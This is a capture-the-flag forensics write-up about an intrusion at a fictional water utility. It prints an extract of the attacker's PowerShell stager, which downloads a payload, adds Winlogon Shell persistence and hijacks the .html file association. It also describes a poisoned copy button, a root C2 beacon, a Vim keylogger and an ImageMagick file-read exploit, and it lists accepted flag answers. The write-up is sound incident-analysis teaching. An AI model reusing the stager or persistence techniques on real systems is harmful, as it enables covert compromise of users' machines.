# Shutter Island

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | forensics |
| Challenges | 14 after [Dead Drop](../../osint/dead-drop/), from Genesis (50 points, 65 solves) to Tamper Root (100 points, 54 solves) |
| Flags | `HLB2026{...}` |

The rest of the mission that starts with [Dead Drop](../../osint/dead-drop/): data stolen from AquaTerv, the water utility. It goes through three machines: the workstation of an employee, Jon Varek (Windows user `Zenith`), the DNS server that sent him to a fake site, and the AquaWatch web server that let the attacker in.

| Question | Challenge | Covered |
|---|---|---|
| 2, 3 | Genesis, Mr. Sam | no |
| 4 | Under the Root | [yes](#under-the-root-a-script-that-never-touched-the-disk) |
| 5 | The Man Who Wasn't There | [yes](#the-man-who-wasnt-there-the-poisoned-copy-button) |
| 6 | Unseen | [yes](#unseen-two-persistence-mechanisms) |
| 7 | Is Falling Down My Fair Lady | [yes](#is-falling-down-my-fair-lady-and-prelude-the-dns-server) |
| 8 | Prelude | [yes](#is-falling-down-my-fair-lady-and-prelude-the-dns-server) |
| 9, 10 | The Prestige, Oh My DNS | [yes](#the-prestige-and-oh-my-dns-cleaning-the-dns-server) |
| 11 to 15 | AquaWatch is Down, Exfil, Conn, Upsurge, Ctrl2, Tamper Root | [yes](#aquawatch-how-the-attacker-got-in) |

`192.168.222.0/24` is the lab's internal network. One public address in the evidence is masked.

## The workstation

The image is an EWF set (`dump.E01` to `E14`) of Jon Varek's Windows machine, `DESKTOP-D0NSMDE`, mounted read-only:

```bash
ewfmount dump.E01 /mnt/ewf
mount -o loop,ro /mnt/ewf/ewf1 /mnt/windows
```

There is no memory image, no hibernation file, and the Linux `ntfs3` driver hides the USN journal and alternate data streams. What's left for anything "fileless" is `pagefile.sys` (6.4 GB), the MFT and the registry hives.

### Under the Root: a script that never touched the disk

A sweep of the MFT for scripts finds one, `C:\Users\Zenith\windows-network-diagnostic.ps1`. It's a decoy, a real diagnostic tool, and submitting it was rejected.

The Chrome history shows seven visits to an internal-looking portal, `updates.centrale.local`, with no download. The page bodies are in Chrome's disk cache, but **gzip-compressed**, so `strings` and `grep` see nothing. We carved every gzip stream by its magic bytes and inflated it:

```python
import zlib, re, glob
pat = re.compile(rb'\x1f\x8b\x08')
for f in glob.glob('/mnt/windows/Users/Zenith/AppData/Local/Google/Chrome/User Data/Default/Cache/Cache_Data/*'):
    d = open(f, 'rb').read()
    for m in pat.finditer(d):
        try:
            dec = zlib.decompressobj(31).decompress(d[m.start():m.start()+400000])
        except Exception:
            continue
        if b'Mises' in dec and b'Centrale' in dec:
            open('page_%d.html' % m.start(), 'wb').write(dec)
```

`decompressobj(31)` means "gzip header, maximum window". It gave four versions of the portal page, an "Update Manager" for a power plant, with commands to copy. Two versions are poisoned: they add an invisible `IEX` line that downloads and runs `update-helper.ps1`. PowerShell's history file keeps a single line, `Get-WindowsUpdate`: the last *visible* line of the pasted block. The flag is the script name.

### The Man Who Wasn't There: the poisoned copy button

The two clean versions of the page call `copyCode` 27 times and `copyPoisoned` never. In the poisoned ones, one card's copy button calls `copyPoisoned`, which appends the hidden line to what goes in the clipboard. Jon pasted it into PowerShell himself.

Searching the pagefile for `function Verb-Noun` also finds names like `Run-RemoteScript` or `Hide-Console`. They come from Windows Defender's signature database paged into memory, not from the attack.

### Unseen: two persistence mechanisms

Rather than look for files, we searched the pagefile for the persistence commands:

```bash
grep -abo -e 'reg add' -e 'Winlogon' -e 'homepage.html' -e '=== CONFIGURATION' /mnt/windows/pagefile.sys
```

At offset `1245638497` sits a complete HTTP response from nginx, headers included (`Date: Thu, 13 Aug 2026 20:35:30 GMT`, `Content-Length: 1617`): the script as the server sent it. An extract, with the operator's French comments:

```powershell
$botPath = "C:\Windows\System32\scvhost.exe"
$tmpPath = "C:\Users\Zenith\AppData\Local\Google\Chrome\homepage.html"
#$webClient.DownloadFile($botUrl, $botPath)
Invoke-WebRequest -Uri $tmpPayloadUrl -OutFile $tmpPath
# === 3. Persistance via Winlogon Shell (logon script silent) ===
$regPath = "HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
Set-ItemProperty -Path $regPath -Name "Shell" -Value "explorer.exe, powershell.exe -nop -w hidden -c start `$env:Google\Chrome\homepage.html"
# === 4. Hijack des fichiers .txt pour exécuter le bot C2 ===
$htmlExtKey = "HKCU:\Software\Classes\.html"
$htmlHandler = "HtmlXsedi958qersedf56"
Set-ItemProperty -Path $htmlExtKey -Name "(Default)" -Value $htmlHandler
$openCmdKey = "HKCU:\Software\Classes\$htmlHandler\shell\open\command"
$hijackCommand = "`"$botPath`" && msedge.exe `"%1`""
Set-ItemProperty -Path $openCmdKey -Name "(Default)" -Value $hijackCommand
```

At each logon, the `Shell` value opens `homepage.html`, and the hijacked `.html` association runs a binary first, then hands the file to Edge. The registry hives confirm both values, and the `.html` keys were last written at 20:35:30, the second the nginx header gives. The pagefile holds three revisions of the script; the download of `scvhost.exe` is commented out in all of them, and no such file exists in the MFT.

This question cost us many tries. These were rejected:

```text
HLB2026{T1547.004_C:\Users\Zenith\AppData\Local\Google\Chrome\homepage.html:T1546.001_C:\Windows\System32\scvhost.exe}
HLB2026{T1547.004_homepage.html:T1546.001_scvhost.exe}
HLB2026{WinlogonHelperDLL_C:\Users\...\homepage.html:ChangeDefaultFileAssociation_C:\...\scvhost.exe}
```

and more variants of the same pair. The combination finally accepted was **T1547.001** with `C:\Users\Zenith\AppData\Local\Google\Chrome\homepage.html`, and **T1546.001** with `C:\Windows\System32\bdcedit.exe`. So the expected technique for the `Shell` value was T1547.001 (Registry Run Keys / Startup Folder) rather than T1547.004 (Winlogon Helper), and the expected binary wasn't the `scvhost.exe` of the scripts we recovered. Our notes don't say where `bdcedit.exe` was found.

## Is Falling Down My Fair Lady and Prelude: the DNS server

The two poisoned page captures name different staging hosts: `192.168.222.132:8443`, inside the network, and a public address. The Dead Drop network diagram gives `192.168.222.132` to the legitimate `updates.centrale.local` (`SRV-WEB-INT`), and shows a separate `dnsmasq` DNS server.

On the live DNS instance, `/etc/dnsmasq.d/centrale.conf` redirects `updates.centrale.local` to the public address. That's the spoofed domain, the legitimate address and the malicious one asked by question 7, and the compromised server of question 8 is the DNS server itself.

## The Prestige and Oh My DNS: cleaning the DNS server

> Identifiez-les et nettoyez la machine.

The first commands on the instance failed with `fork: Resource temporarily unavailable`: the attacker's processes had filled the container's limit of 128 PIDs. Listing `/proc` directly showed many MOTD and `curl` processes. Once those were stopped, we found:

| Mechanism | What it does |
|---|---|
| `/etc/dnsmasq.d/centrale.conf` | the DNS redirection |
| `/etc/update-motd.d/99-system-health` | runs at each login, decodes `203.0.113.99` from hex bytes, starts a root beacon on port 8443 |
| `/etc/cron.d/sysstat-collect` | the same beacon every 15 minutes |
| account `svc_update` | created on 15 and 16 July, passwordless sudo, SSH key, used from `203.0.113.42` |
| `/home/water_technician/.vim/plugin/defaults.vim` | loads `.vim/.vibindings`, which copies every saved file to `/dev/shm/.editor_swap`: a keylogger for Vim |
| `/tmp/.c` | a loop that reports the `liblzma` version to the C2's `/api/drop` every 15 minutes |

One trap: `/tmp/.c` makes `liblzma` look backdoored, with a `5.6.1` version next to the normal `5.4.1` (5.6.1 is the version of the real 2024 xz backdoor). But the two library files have exactly the same SHA-256. The library is legitimate and shouldn't be deleted.

For Oh My DNS, the initial access was the account `water_technician`, logged in from `203.0.113.42` on 15/07/2026 at 14:15:07 GMT+1, and the keylogger is `.vibindings`.

## AquaWatch: how the attacker got in

The only server reachable from the internet with a way to the DNS server is AquaWatch, a site where field staff report incidents with photos. Its logs tell the story of 15 July 2026 (times UTC):

| Time | Event |
|---|---|
| before 09:47 | `203.0.113.42` explores the site (AquaWatch is Down: that's the attacker's IP) |
| 09:47:31 and 09:52:18 | two reports with a PNG attached: `IMG_20260810_094731.png` as "M. Dossou", `photo_compteur_nord.png` as "A. Koura" |
| 10:07 to 11:05 | SSH session as `water_technician` from `203.0.113.42` |
| 10:30:44 | `/opt/report-processor/config.yml` modified |
| 10:32:01 | a root job starts `process_reports.sh` |
| 10:32:02 | the injected command runs as root |
| 10:40:25 | key added to `/home/water_technician/.ssh/authorized_keys` |
| 11:02:45 | an archive is sent to `203.0.113.99:8443`, then `auth.log` and the shell history are cleaned |

- **Exfil**: the PNGs exploit **CVE-2022-44268**, a bug in ImageMagick: a PNG with a `tEXt` chunk named `profile` makes ImageMagick embed the content of the named file into the image it produces. The attacker read `/etc/passwd` and an AquaWatch configuration with credentials this way.
- **Ctrl2** asks for the files read, the uploaded file names and the names used to submit the reports: the two files above, the two PNG names, and the two reporter names.
- **Conn**: the leaked credentials open SSH as `water_technician`. `auth.log` no longer has the successful login, because the attacker deleted those lines, but the session log kept it.
- **Upsurge**: `config.yml` is writable by the technical account's group, and the root job runs whatever is in its `post_command` field. That's the privilege escalation. The persistence is the SSH key in `authorized_keys`.
- **Tamper Root**: the root execution is the job at 10:32:01, running the injected command at 10:32:02.

## Genesis and Mr. Sam

Question 2 asks which internal user the data was taken from, and question 3 for the user's password from the disk image. The team solved both, but our notes don't keep how, so they aren't covered.
